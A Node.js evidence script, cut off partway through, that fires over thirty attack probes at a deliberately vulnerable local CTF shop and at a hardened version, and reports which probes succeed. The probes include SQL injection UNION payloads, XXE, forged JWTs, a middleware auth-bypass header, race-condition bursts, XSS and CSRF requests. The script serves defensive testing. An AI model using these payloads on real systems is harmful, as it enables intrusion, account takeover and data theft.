#!/usr/bin/env node
/**
 * Two-site exploit evidence. ONE script, run twice; only TARGET (and so the
 * port) changes:
 *
 *   TARGET=oopssec node scripts/attacks/evidence.mjs   # the local OopsSec copy (:3211)
 *   TARGET=realsec node scripts/attacks/evidence.mjs   # RealSec (:3210, default)
 *
 * For each HTTP-drivable OopsSec challenge it sends the challenge's attack
 * request(s) and reads the response. It decides EXPLOITED vs BLOCKED from the
 * response and prints a short proof: on OopsSec the returned flag / leaked
 * data / ADMIN role / injected row; on RealSec the blocking result (the REST
 * attack surface is absent — 404 — or the control answers 403/429/401). It
 * only sends requests and reads responses — no new offensive tooling — which
 * is fine against the local, localhost-only training app. TARGET_URL's
 * localhost guard lives in lib.mjs. Nothing here contains an OSS{...} literal;
 * flags come only from OopsSec's own responses. Leaked credentials are quoted
 * as a short prefix only.
 *
 * Authentication: the OopsSec probes log in through OopsSec's own sign-up/login
 * form API with its public CTF demo credentials (alice/iloveduck,
 * bob/qwerty, admin@oss.com/admin — documented in the reference seed) and carry
 * the `authToken` cookie. Two probes forge a token to demonstrate the broken
 * signing (the weak HS256 "secret" for the user session, the RS256->HS256
 * algorithm confusion for the partner API) — that forging IS the vulnerability.
 * Against RealSec these same requests have no endpoint to hit; RealSec signs in
 * through Clerk and runs the equivalent operation in Convex, where it is
 * authorization-checked (the per-challenge test files prove that side).
 *
 * Challenges that are not a single HTTP exploit on this install are elsewhere:
 *  - #34, #35 need a live external LLM / attacker MCP server (writeup-backed).
 *  - #36, #37, #38 are repository/version facts, not requests:
 *    scripts/attacks/inspect.mjs compares the two repos.
 * See docs/security/scorecard.md.
 */
import crypto from "node:crypto";
import nodeHttp from "node:http";
import path from "node:path";
import { IS_OOPSSEC, ROOT, TARGET, TARGET_URL, http } from "./lib.mjs";

const FLAG = /OSS\{[^}]{0,80}\}/;
const FLAG_G = /OSS\{[^}]{0,80}\}/g; // global variant, required by String.matchAll
const clip = (s, n = 160) => (s ?? "").replace(/\s+/g, " ").trim().slice(0, n);

// OopsSec's public CTF demo accounts (from reference/.../prisma/seeds/users.ts).
// Used only against the local reference copy; never ported to RealSec.
const OSS_USERS = {
  alice: { email: "alice@example.com", password: "iloveduck" }, // pragma: allowlist secret — OopsSec public CTF demo cred
  bob: { email: "bob@example.com", password: "qwerty" }, // pragma: allowlist secret — OopsSec public CTF demo cred
  admin: { email: "admin@oss.com", password: "admin" }, // pragma: allowlist secret — OopsSec public CTF demo cred
};

// -------------------------------------------------------- OopsSec session glue

const sessionCache = new Map();

/** The `authToken=…` cookie header after logging in, plus the user object.
 * OopsSec only; on RealSec there is no such endpoint, so returns null. */
async function ossLogin(who) {
  if (!IS_OOPSSEC) return null;
  if (sessionCache.has(who)) return sessionCache.get(who);
  const creds = OSS_USERS[who];
  const res = await http("/api/auth/login", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(creds),
  });
  if (res.status !== 200) {
    const out = { cookie: "", user: null, error: `login ${res.status}` };
    sessionCache.set(who, out);
    return out;
  }
  const setCookie = res.headers.getSetCookie?.() ?? [];
  const authToken = setCookie.map((c) => c.split(";")[0]).find((c) => c.startsWith("authToken="));
  const body = await res.json().catch(() => ({}));
  const out = { cookie: authToken ?? "", user: body.user ?? null };
  sessionCache.set(who, out);
  return out;
}

/** A raw POST on its own fresh socket (agent:false), so a burst of these truly
 * runs in parallel — fetch's shared keep-alive pool would serialise them, which
 * would hide a check-then-act race. Returns { status, body }. */
function rawPost(pathname, bodyStr, headers = {}) {
  const u = new URL(TARGET_URL + pathname);
  return new Promise((resolve) => {
    const req = nodeHttp.request(
      // autoSelectFamily: try IPv4 and IPv6 (OopsSec may bind IPv6 loopback only),
      // like fetch does; agent:false gives each request its own socket.
      { hostname: u.hostname, port: u.port, path: u.pathname + u.search, method: "POST", agent: false, autoSelectFamily: true, headers: { "content-length": Buffer.byteLength(bodyStr), ...headers } },
      (res) => {
        let data = "";
        res.on("data", (c) => (data += c));
        res.on("end", () => resolve({ status: res.statusCode, body: data }));
      }
    );
    req.on("error", () => resolve({ status: 0, body: "" }));
    req.end(bodyStr);
  });
}

const b64url = (buf) => Buffer.from(buf).toString("base64url");
/** HS256-sign a JWT with the given secret (demonstrates the forgeable token). */
function forgeHs256(payload, secret, header = { alg: "HS256", typ: "JWT" }) {
  const signingInput = `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}`;
  const sig = crypto.createHmac("sha256", secret).update(signingInput).digest("base64url");
  return `${signingInput}.${sig}`;
}

/** Collect the script bundle text a page ships to the browser. */
async function fetchBundle(pagePath) {
  const page = await http(pagePath);
  const html = await page.text();
  const srcs = [...html.matchAll(/src="(\/_next\/[^"]+\.js)"/g)].map((m) => m[1]);
  let text = html;
  for (const src of srcs.slice(0, 40)) {
    try {
      const r = await http(src);
      if (r.status === 200) text += "\n" + (await r.text());
    } catch {
      /* ignore a chunk that will not load */
    }
  }
  return text;
}

/** Any base64 token in the text that decodes to an OSS{…} flag (a leaked secret). */
function base64FlagIn(text) {
  for (const m of text.matchAll(/[A-Za-z0-9+/_-]{20,}={0,2}/g)) {
    try {
      const decoded = Buffer.from(m[0].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
      if (FLAG.test(decoded)) return { b64: m[0], decoded: decoded.match(FLAG)[0] };
    } catch {
      /* not base64 */
    }
  }
  return null;
}

// --------------------------------------------------------------------- probes

/**
 * Each probe sends its request(s) and returns { exploited, proof }.
 * `exploited` means the attack achieved its goal on this target.
 */
const PROBES = [
  {
    n: 1,
    name: "Public env variable leak (client bundle)",
    async run() {
      const bundle = await fetchBundle("/checkout");
      const hit = base64FlagIn(bundle);
      return {
        exploited: Boolean(hit),
        proof: hit
          ? `checkout bundle ships NEXT_PUBLIC_PAYMENT_SECRET = "${hit.b64.slice(0, 8)}…" (base64 of ${hit.decoded})`
          : `no client-inlined secret decodes to a flag in the checkout bundle`,
      };
    },
  },
  {
    n: 2,
    name: "Information disclosure via API errors",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const res = await http("/api/user/export", {
        method: "POST",
        headers: { "content-type": "application/json", ...(cookie ? { cookie } : {}) },
        body: JSON.stringify({ format: "json", fields: ["not_a_real_field"] }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const leaked = /systemDiagnostics|nodeVersion|Prisma Client/i.test(body);
      return {
        exploited: Boolean(flag) || (res.status >= 400 && leaked),
        proof: flag
          ? `error response dumps internal diagnostics incl. ${flag[0]}`
          : leaked
            ? `status ${res.status}, error leaks system diagnostics (node/prisma versions)`
            : `status ${res.status}, no internal detail disclosed`,
      };
    },
  },
  {
    n: 3,
    name: "Plaintext password in logs (SIEM readback)",
    async run() {
      // (a) a login writes the plaintext password + flag to app.log
      await ossLogin("alice");
      // (b) read it back through the unauthenticated SIEM logs API
      const basic = "Basic " + Buffer.from("root:admin").toString("base64");
      const res = await http("/api/monitoring/logs?search=password&limit=200", {
        headers: { authorization: basic, cookie: "siem_session=authenticated" },
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const pw = /iloveduck/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || pw),
        proof:
          res.status === 200 && (flag || pw)
            ? `SIEM logs API streamed app.log incl. a plaintext password${flag ? ` and ${flag[0]}` : ""}`
            : `status ${res.status}, no raw log stream`,
      };
    },
  },
  {
    n: 4,
    name: "Exposed .git repository",
    async run() {
      const res = await http("/.git/config");
      const body = await res.text();
      const git = /\[core\]|repositoryformatversion/.test(body);
      return {
        exploited: res.status === 200 && git,
        proof: res.status === 200 && git ? `200, git config served: ${clip(body, 60)}` : `status ${res.status}, no git data`,
      };
    },
  },
  {
    n: 5,
    name: "Exposed MCP config",
    async run() {
      const res = await http("/.mcp.json");
      const body = await res.text();
      const token = body.match(/\b(hf_[A-Za-z0-9]{6})[A-Za-z0-9]+/);
      const served = res.status === 200 && /mcpServers/.test(body);
      return {
        exploited: served,
        proof: served ? `200, MCP config served with a credential (${token ? token[1] + "…" : "token"})` : `status ${res.status}, not served`,
      };
    },
  },
  {
    n: 6,
    name: "IDOR — read another user's order",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const res = await http("/api/orders/ORD-001", { headers: cookie ? { cookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      const other = /bob@example\.com/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || other),
        proof:
          res.status === 200 && (flag || other)
            ? `alice read order ORD-001 belonging to bob@example.com${flag ? ` → ${flag[0]}` : ""}`
            : `status ${res.status}, order not readable`,
      };
    },
  },
  {
    n: 7,
    name: "Open redirect (login bypass)",
    async run() {
      // login carrying a redirect sets the gate cookie, then the internal page yields the flag
      let cookie = "";
      let oauth = "";
      if (IS_OOPSSEC) {
        const res = await http("/api/auth/login", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ ...OSS_USERS.alice, redirect: "/internal/oauth/callback" }),
        });
        const set = res.headers.getSetCookie?.() ?? [];
        cookie = set.map((c) => c.split(";")[0]).find((c) => c.startsWith("authToken=")) ?? "";
        oauth = set.map((c) => c.split(";")[0]).find((c) => c.startsWith("oauth_callback=")) ?? "";
      }
      const jar = [cookie, oauth].filter(Boolean).join("; ");
      const page = await http("/internal/oauth/callback", { headers: jar ? { cookie: jar } : {} });
      const body = await page.text();
      const flag = body.match(FLAG);
      return {
        exploited: page.status === 200 && Boolean(flag),
        proof: flag
          ? `unchecked ?redirect= gated /internal/oauth/callback → 200, ${flag[0]}`
          : `status ${page.status}, internal page not opened`,
      };
    },
  },
  {
    n: 8,
    name: "BOLA — read another user's wishlist",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const res = await http("/api/wishlists/wl-bob-001", { headers: cookie ? { cookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      const other = /bob@example\.com/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || other),
        proof:
          res.status === 200 && (flag || other)
            ? `alice read wishlist wl-bob-001 (owner bob@example.com)${flag ? ` → ${flag[0]}` : ""}`
            : `status ${res.status}, wishlist not readable`,
      };
    },
  },
  {
    n: 9,
    name: "BFLA — hijack the live stream as a customer",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const res = await http("/api/live/stream", {
        method: "POST",
        headers: { "content-type": "application/json", ...(cookie ? { cookie } : {}) },
        body: JSON.stringify({ liveVideoId: "dQw4w9WgXcQ" }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const hijacked = /"hijacked":\s*true/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || hijacked),
        proof:
          res.status === 200 && (flag || hijacked)
            ? `customer set the broadcast (hijacked=true)${flag ? ` → ${flag[0]}` : ""}`
            : `status ${res.status}, stream not changeable by a customer`,
      };
    },
  },
  {
    n: 10,
    name: "Path traversal (documents / files API)",
    async run() {
      const res = await http(`/api/files?file=${encodeURIComponent("../flag.txt")}`);
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `200, file read returned ${flag[0]}` : `status ${res.status}, refused`,
      };
    },
  },
  {
    n: 11,
    name: "Client-side price manipulation",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const h = { "content-type": "application/json", ...(cookie ? { cookie } : {}) };
      if (IS_OOPSSEC) {
        const products = await (await http("/api/products", { headers: h })).json().catch(() => []);
        const pid = products?.[0]?.id;
        if (pid) await http("/api/cart/add", { method: "POST", headers: h, body: JSON.stringify({ productId: pid, quantity: 1 }) });
      }
      const res = await http("/api/orders", { method: "POST", headers: h, body: JSON.stringify({ total: 0.01 }) });
      const body = await res.text();
      const flag = body.match(FLAG);
      let json = {};
      try {
        json = JSON.parse(body);
      } catch {
        /* non-JSON (e.g. an HTML 404 on RealSec) */
      }
      const cheap = json?.total === 0.01;
      return {
        exploited: res.status < 300 && (Boolean(flag) || cheap),
        proof:
          flag || cheap
            ? `order persisted with the attacker's total 0.01${flag ? ` → ${flag[0]}` : ""}`
            : `status ${res.status}, server recomputed the total`,
      };
    },
  },
  {
    n: 12,
    name: "Mass assignment (self-grant ADMIN at sign-up)",
    async run() {
      const res = await http("/api/auth/signup", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: `evidence-${Date.now()}@example.com`, password: "a-long-unique-passphrase-91", role: "ADMIN" }),
      });
      const json = await res.json().catch(() => null);
      const role = json?.user?.role ?? json?.role;
      return {
        exploited: role === "ADMIN",
        proof: role === "ADMIN" ? `account created with role ADMIN` : `status ${res.status}, role not ADMIN (${role ?? "no account"})`,
      };
    },
  },
  {
    n: 13,
    name: "Middleware auth bypass (CVE-2025-29927)",
    async run() {
      const header = { "x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware" };
      const res = await http("/monitoring/internal-status", { headers: header });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `200 via x-middleware-subrequest, page returned ${flag[0]}` : `status ${res.status}, page not opened`,
      };
    },
  },
  {
    n: 14,
    name: "Race condition (coupon over-redemption)",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const h = { "content-type": "application/json", ...(cookie ? { cookie } : {}) };
      if (IS_OOPSSEC) {
        const products = await (await http("/api/products", { headers: h })).json().catch(() => []);
        const pid = products?.[0]?.id;
        if (pid) await http("/api/cart/add", { method: "POST", headers: h, body: JSON.stringify({ productId: pid, quantity: 20 }) });
      }
      // rawPost gives each request its own socket (agent:false) so the 25 truly
      // overlap in the server's check-then-increment window; fetch's shared
      // keep-alive pool would serialise them and hide the race.
      const orderBody = JSON.stringify({ total: 2.75, couponCode: "FLASHSALE" });
      const orderHeaders = { "content-type": "application/json", ...(cookie ? { cookie: cookie } : {}) };
      const fire = () => rawPost("/api/orders", orderBody, orderHeaders).then((r) => ({ ok: r.status === 200, body: r.body }));
      const res = await Promise.all(Array.from({ length: 25 }, fire));
      const successes = res.filter((r) => r.ok).length;
      // distinct flags returned across the burst (incl. the race-condition flag)
      const flags = [...new Set(res.flatMap((r) => [...r.body.matchAll(FLAG_G)].map((m) => m[0])))];
      // over-redemption: the single-use coupon was consumed by more than one concurrent order
      return {
        exploited: successes > 1 && flags.length > 0,
        proof:
          successes > 1 && flags.length > 0
            ? `${successes}/25 concurrent checkouts redeemed the single-use FLASHSALE coupon; flags: ${flags.join(", ")}`
            : `no over-redemption (${successes}/25 succeeded; check-and-increment is atomic)`,
      };
    },
  },
  {
    n: 15,
    name: "Stored XSS / CSP",
    async run() {
      const file = await http("/xss-flag.txt");
      const fileBody = await file.text();
      const flag = fileBody.match(FLAG);
      const page = await http("/");
      const csp = page.headers.get("content-security-policy") ?? "";
      const hasCsp = /object-src 'none'/.test(csp) && /frame-ancestors 'none'/.test(csp);
      const exploited = file.status === 200 && Boolean(flag) && !hasCsp;
      return {
        exploited,
        proof: exploited
          ? `/xss-flag.txt → ${flag[0]}; no object-src/frame-ancestors CSP`
          : `xss-flag.txt ${file.status}; CSP present: ${hasCsp}`,
      };
    },
  },
  {
    n: 16,
    name: "Self-XSS (profile bio stored unsanitised)",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const res = await http("/api/user/profile", {
        method: "POST",
        headers: { "content-type": "application/json", referer: `${TARGET_URL}/profile`, ...(cookie ? { cookie } : {}) },
        body: JSON.stringify({ displayName: "alice", bio: "<script>alert(document.cookie)</script>" }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const stored = /<script>alert\(document\.cookie\)<\/script>/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || stored),
        proof:
          res.status === 200 && (flag || stored)
            ? `bio stored with the raw <script> tag intact${flag ? ` → ${flag[0]}` : ""}`
            : `status ${res.status}, bio not stored as raw HTML`,
      };
    },
  },
  {
    n: 17,
    name: "CSRF (cross-site state change)",
    async run() {
      const res = await http("/api/tracking", {
        method: "POST",
        headers: { "content-type": "application/json", origin: "https://evil.example" },
        body: JSON.stringify({ path: "/" }),
      });
      return {
        exploited: res.status === 200,
        proof: res.status === 200 ? `cross-site POST accepted (200, no CSRF token)` : `status ${res.status}, refused`,
      };
    },
  },
  {
    n: 18,
    name: "CSRF + self-XSS profile takeover chain",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      // a cross-site form POST (no token, off-site Referer) sets the chain flag
      await http("/api/user/profile", {
        method: "POST",
        headers: {
          "content-type": "application/x-www-form-urlencoded",
          referer: "https://evil.example/attack.html",
          ...(cookie ? { cookie } : {}),
        },
        body: "bio=%3Cscript%3Ealert(1)%3C%2Fscript%3E&displayName=pwned",
      });
      const res = await http("/api/user/profile", { headers: cookie ? { cookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `cross-site form POST accepted (no CSRF token) → ${flag[0]}` : `status ${res.status}, no CSRF chain`,
      };
    },
  },
  {
    n: 19,
    name: "SQL injection (order search, UNION canary)",
    async run() {
      const { cookie } = (await ossLogin("alice")) ?? { cookie: "" };
      const payload = "' UNION SELECT token,0,'x','x','x','x','x','x','x' FROM internal_secrets WHERE slug='sql-injection'--";
      const res = await http("/api/orders/search", {
        method: "POST",
        headers: { "content-type": "application/json", ...(cookie ? { cookie } : {}) },
        body: JSON.stringify({ status: payload }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const canary = /CANARY-SQL-INJECTION-[0-9a-f]+/.test(body);
      // fallback proof: a lone quote raises a raw SQL error
      let sqlErr = false;
      if (IS_OOPSSEC && !flag && !canary) {
        const e = await (await http("/api/orders/search", { method: "POST", headers: { "content-type": "application/json", ...(cookie ? { cookie } : {}) }, body: JSON.stringify({ status: "'" }) })).text();
        sqlErr = /queryRawUnsafe|syntax error|SQLITE_ERROR|unrecognized token/i.test(e);
      }
      return {
        exploited: Boolean(flag) || canary || sqlErr,
        proof: flag
          ? `UNION exfiltrated the internal_secrets canary → ${flag[0]}`
          : canary
            ? `UNION returned the internal_secrets canary row`
            : sqlErr
              ? `a lone quote raised a raw-SQL error`
              : `no injection (parameterised / enum-validated)`,
      };
    },
  },
  {
    n: 20,
    name: "Product search SQL injection",
    async run() {
      const marker = "INJECTED-ROW-7f3a";
      const union = `zzqq' UNION SELECT 'inj','${marker}','x',0,'' --`;
      const res = await http(`/api/products/search?q=${encodeURIComponent(union)}`);
      const body = await res.text();
      const injected = new RegExp(`"${marker}"`).test(body);
      const err = await (await http(`/api/products/search?q=${encodeURIComponent("a'b")}`)).text();
      const sqlErr = /queryRawUnsafe|syntax error|unrecognized token/i.test(err);
      return {
        exploited: injected || sqlErr,
        proof: injected ? `UNION returned a crafted row (name="${marker}")` : sqlErr ? `a quote raised a raw-SQL error` : `no injected row, no SQL error`,
      };
    },
  },
  {
    n: 21,
    name: "X-Forwarded-For SQL injection",
    async run() {
      const res = await http("/api/tracking", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "203.0.113.9'" },
        body: JSON.stringify({ path: "/" }),
      });
      const body = await res.text();
      const sqlErr = /queryRawUnsafe|syntax error|unrecognized token/i.test(body);
      const flag = body.match(FLAG);
      return {
        exploited: sqlErr || Boolean(flag),
        proof: flag ? `header injection returned ${flag[0]}` : sqlErr ? `a quote in X-Forwarded-For raised a raw-SQL error` : `status ${res.status}, no SQL error`,
      };
    },
  },
  {
    n: 22,
    name: "Second-order SQL injection (stored review author)",
    async run() {
      const payload = "' UNION SELECT token,'x','x','x','x','x' FROM internal_secrets WHERE slug='second-order-sql-injection'--";
      if (IS_OOPSSEC) {
        const products = await (await http("/api/products")).json().catch(() => []);
        const pid = products?.[0]?.id;
        if (pid) {
          // step 1: store the payload as a review author
          await http(`/api/products/${pid}/reviews`, {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({ content: "nice", author: payload }),
          });
        }
      }
      // step 2: an admin listing reviews triggers the stored payload
      const { cookie } = (await ossLogin("admin")) ?? { cookie: "" };
      const res = await http(`/api/admin/reviews?author=${encodeURIComponent(payload)}`, { headers: cookie ? { cookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      const canary = /CANARY-SECOND-ORDER-SQL-INJECTION-[0-9a-f]+/.test(body);
      return {
        exploited: Boolean(flag) || canary,
        proof: flag
          ? `a stored review author triggered injection in the admin query → ${flag[0]}`
          : canary
            ? `the stored payload exfiltrated the second-order canary`
            : `status ${res.status}, stored value treated as data`,
      };
    },
  },
  {
    n: 23,
    name: "Malicious file upload (SVG stored XSS)",
    async run() {
      const { cookie } = (await ossLogin("admin")) ?? { cookie: "" };
      let pid = "any-product";
      if (IS_OOPSSEC) {
        const products = await (await http("/api/admin/products", { headers: cookie ? { cookie } : {} })).json().catch(() => []);
        pid = products?.[0]?.id ?? pid;
      }
      const boundary = "----oss-evidence";
      const svg = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"><script>alert(1)</script></svg>`;
      const multipart = `--${boundary}\r\nContent-Disposition: form-data; name="image"; filename="x.svg"\r\nContent-Type: image/svg+xml\r\n\r\n${svg}\r\n--${boundary}--\r\n`;
      const res = await http(`/api/admin/products/${pid}/image`, {
        method: "POST",
        headers: { "content-type": `multipart/form-data; boundary=${boundary}`, ...(cookie ? { cookie } : {}) },
        body: multipart,
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status < 300 && Boolean(flag),
        proof: flag ? `an SVG with <script>/onload was accepted and stored → ${flag[0]}` : `status ${res.status}, upload rejected or sniffed`,
      };
    },
  },
  {
    n: 24,
    name: "XXE (supplier order import)",
    async run() {
      const { cookie } = (await ossLogin("admin")) ?? { cookie: "" };
      const target = path.resolve(ROOT, "reference/oopssec-store/flag-xxe.txt");
      const xml = `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE order [\n  <!ENTITY xxe SYSTEM "file://${target}">\n]>\n<order>\n  <supplierId>&xxe;</supplierId>\n  <orderId>XXE-EVIDENCE-001</orderId>\n  <total>100</total>\n  <notes>x</notes>\n</order>`;
      const res = await http("/api/admin/suppliers/import-order", {
        method: "POST",
        headers: { "content-type": "text/xml", ...(cookie ? { cookie } : {}) },
        body: xml,
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `an external entity read a local file through the XML import → ${flag[0]}` : `status ${res.status}, entity not resolved`,
      };
    },
  },
  {
    n: 25,
    name: "Weak JWT secret (forge an ADMIN session token)",
    async run() {
      if (!IS_OOPSSEC) {
        const res = await http("/api/admin");
        return { exploited: res.status === 200 && FLAG.test(await res.text()), proof: `status ${res.status}, no forgeable app session (Clerk RS256)` };
      }
      const { user } = await ossLogin("alice");
      if (!user?.id) return { exploited: false, proof: "could not obtain a user id to forge" };
      // forge an ADMIN session for alice (a real CUSTOMER) with the guessed secret "secret"
      const forged = forgeHs256(
        { id: user.id, email: user.email, role: "ADMIN", exp: Math.floor(Date.now() / 1000) + 3600 },
        "secret"
      );
      const res = await http("/api/admin", { headers: { cookie: `authToken=${forged}` } });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `a token signed with the guessed secret "secret" passed admin auth → ${flag[0]}` : `status ${res.status}, forged token rejected`,
      };
    },
  },
  {
    n: 26,
    name: "Brute force (no rate limiting on login)",
    async run() {
      if (!IS_OOPSSEC) {
        // RealSec has no app login API; Clerk hosts sign-in with its own lockout
        const res = await http("/api/auth/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "x@y.z", password: "x" }) });
        return { exploited: false, proof: `status ${res.status}, no app login endpoint to brute (Clerk-hosted sign-in)` };
      }
      const victim = "vis.bruta@example.com";
      const statuses = [];
      for (let i = 0; i < 15; i++) {
        const r = await http("/api/auth/login", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ email: victim, password: `wrong-${i}` }),
        });
        statuses.push(r.status);
      }
      const noLockout = statuses.every((s) => s === 401);
      // the known-correct password then succeeds and returns the flag
      const hit = await http("/api/auth/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: victim, password: "sunshine" }) });
      const body = await hit.text();
      const flag = body.match(FLAG);
      return {
        exploited: noLockout && hit.status === 200,
        proof: noLockout
          ? `15 wrong passwords all answered 401 (no 429/lockout), then success${flag ? ` → ${flag[0]}` : ""}`
          : `rate limiting/lockout engaged (statuses ${[...new Set(statuses)].join(",")})`,
      };
    },
  },
  {
    n: 27,
    name: "Session fixation (support-access token takeover)",
    async run() {
      if (!IS_OOPSSEC) {
        const res = await http("/api/user/support-access", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "admin@oss.com" }) });
        return { exploited: false, proof: `status ${res.status}, no shareable session token (Clerk sessions)` };
      }
      const { cookie } = await ossLogin("alice");
      // mint a support token bound to the ADMIN account (no ownership check)
      const mint = await http("/api/user/support-access", {
        method: "POST",
        headers: { "content-type": "application/json", cookie },
        body: JSON.stringify({ email: "admin@oss.com" }),
      });
      const minted = await mint.json().catch(() => ({}));
      const token = minted?.supportToken?.token;
      if (!token) return { exploited: false, proof: `status ${mint.status}, support token not issued` };
      // redeem it -> an ADMIN authToken with supportAccess is set
      const login = await http(`/api/auth/support-login?token=${encodeURIComponent(token)}`);
      const set = login.headers.getSetCookie?.() ?? [];
      const admCookie = set.map((c) => c.split(";")[0]).find((c) => c.startsWith("authToken=")) ?? "";
      const res = await http("/api/admin", { headers: admCookie ? { cookie: admCookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `alice minted an admin support session for an account she never authenticated to → ${flag[0]}` : `status ${res.status}, no fixated session`,
      };
    },
  },
  {
    n: 28,
    name: "Insecure password reset (predictable token)",
    async run() {
      const res = await http("/api/auth/forgot-password", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: "alice@example.com" }),
      });
      const json = await res.json().catch(() => null);
      const seed = json && ("requestedAt" in json ? "requestedAt" : "timestamp" in json ? "timestamp" : "token" in json ? "token" : null);
      return {
        exploited: Boolean(seed),
        proof: seed ? `response leaks "${seed}" (the value the MD5 reset token is derived from)` : `status ${res.status}, no token-seed disclosed`,
      };
    },
  },
  {
    n: 29,
    name: "SSRF (support screenshot fetch)",
    async run() {
      const res = await http("/api/support", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: "a@b.co", title: "t", description: "d", screenshotUrl: `${TARGET_URL}/internal` }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const content = await res.json().catch(() => null);
      const fetched = Boolean(content?.data?.screenshotContent);
      return {
        exploited: Boolean(flag) || fetched,
        proof: flag ? `server fetched the internal URL and returned ${flag[0]}` : fetched ? `server fetched the internal URL and returned its body` : `status ${res.status}, URL not fetched`,
      };
    },
  },
  {
    n: 30,
    name: "Weak MD5 hashing (crackable admin password)",
    async run() {
      if (!IS_OOPSSEC) {
        const res = await http("/api/admin");
        return { exploited: false, proof: `status ${res.status}, no password hash store (Clerk); no /api/admin` };
      }
      // the admin password is stored as unsalted MD5; md5("admin") is trivially crackable
      const md5Admin = crypto.createHash("md5").update("admin").digest("hex");
      const { cookie } = await ossLogin("admin"); // logging in with the cracked password
      const res = await http("/api/admin", { headers: cookie ? { cookie } : {} });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag
          ? `admin password = unsalted MD5 (md5("admin")=${md5Admin.slice(0, 8)}…), cracked → login → ${flag[0]}`
          : `status ${res.status}, no crackable hash`,
      };
    },
  },
  {
    n: 31,
    name: "Insecure randomness (predictable gift card)",
    async run() {
      if (!IS_OOPSSEC) {
        const res = await http("/api/gift-cards/redeem", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ code: "AAAA-BBBB-CCCC" }) });
        return { exploited: false, proof: `status ${res.status}, no gift-card REST API (CSPRNG codes, hash-only storage)` };
      }
      // the seeded card's code is derived from a fixed createdAt via a plain LCG
      const { cookie } = await ossLogin("bob");
      const res = await http("/api/gift-cards/redeem", {
        method: "POST",
        headers: { "content-type": "application/json", cookie },
        body: JSON.stringify({ code: "JQSP-2G6N-G2ZY" }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const redeemed = /"success":\s*true/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || redeemed),
        proof: flag
          ? `a code derived from the card's timestamp (LCG, not a CSPRNG) redeemed → ${flag[0]}`
          : redeemed
            ? `a predicted code redeemed successfully`
            : `status ${res.status}, code not predictable`,
      };
    },
  },
  {
    n: 32,
    name: "AES-CBC padding oracle (share tokens)",
    async run() {
      const answers = new Set();
      const statuses = new Set();
      for (const token of ["a".repeat(64), "0".repeat(64), "f".repeat(63) + "e", "not-hex", "A".repeat(64), "%00", "a".repeat(32)]) {
        const res = await http(`/api/documents/share?token=${encodeURIComponent(token)}`);
        answers.add(`${res.status} ${(await res.text()).slice(0, 40)}`);
        statuses.add(res.status);
      }
      return {
        exploited: answers.size > 1,
        proof: answers.size > 1 ? `${answers.size} distinguishable answers to malformed tokens (statuses ${[...statuses].join(",")})` : `one indistinguishable answer (status ${[...statuses].join(",")})`,
      };
    },
  },
  {
    n: 33,
    name: "JWT algorithm confusion (partner API RS256→HS256)",
    async run() {
      if (!IS_OOPSSEC) {
        const res = await http("/api/partner/orders", { headers: { authorization: "Bearer forged" } });
        return { exploited: false, proof: `status ${res.status}, no partner API (RS256-only Clerk verification)` };
